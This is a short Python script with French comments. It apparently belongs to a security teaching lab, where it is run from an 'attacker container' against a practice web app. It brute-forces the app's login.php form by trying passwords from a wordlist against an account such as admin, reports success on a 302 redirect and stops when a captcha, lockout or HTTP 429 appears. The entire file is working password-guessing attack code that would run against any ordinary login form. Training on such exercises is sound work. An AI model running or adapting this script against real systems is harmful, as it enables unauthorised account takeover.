#!/usr/bin/env python3
"""Brute force du formulaire de connexion de l'appli.

Usage (depuis le conteneur attaquant) :
    python3 /scripts/brute_login.py --user admin

Succès détecté par la redirection 302 vers index.php renvoyée par login.php.
Sur la version corrigée (captcha + verrouillage), le script est bloqué : c'est
le but de l'exercice 2.
"""
import argparse
import requests


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://web/login.php")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--wordlist", default="/scripts/passwords.txt")
    args = ap.parse_args()

    with open(args.wordlist, encoding="utf-8") as f:
        mots = [m.strip() for m in f if m.strip()]

    print(f"[*] Cible {args.url}  utilisateur={args.user}  ({len(mots)} essais)\n")

    for mdp in mots:
        s = requests.Session()                     # session neuve à chaque essai
        r = s.post(args.url,
                   data={"username": args.user, "password": mdp},
                   allow_redirects=False, timeout=5)
        if r.status_code == 302:                   # login.php redirige en cas de succès
            print(f"[+] TROUVÉ  {args.user} : {mdp}")
            return
        if "captcha" in r.text.lower() or "verrou" in r.text.lower() or r.status_code == 429:
            print(f"[!] Bloqué sur '{mdp}' (protection active) — brute force stoppé.")
            return
        print(f"[-] {mdp}")

    print("\n[*] Terminé : aucun mot de passe trouvé.")


if __name__ == "__main__":
    main()
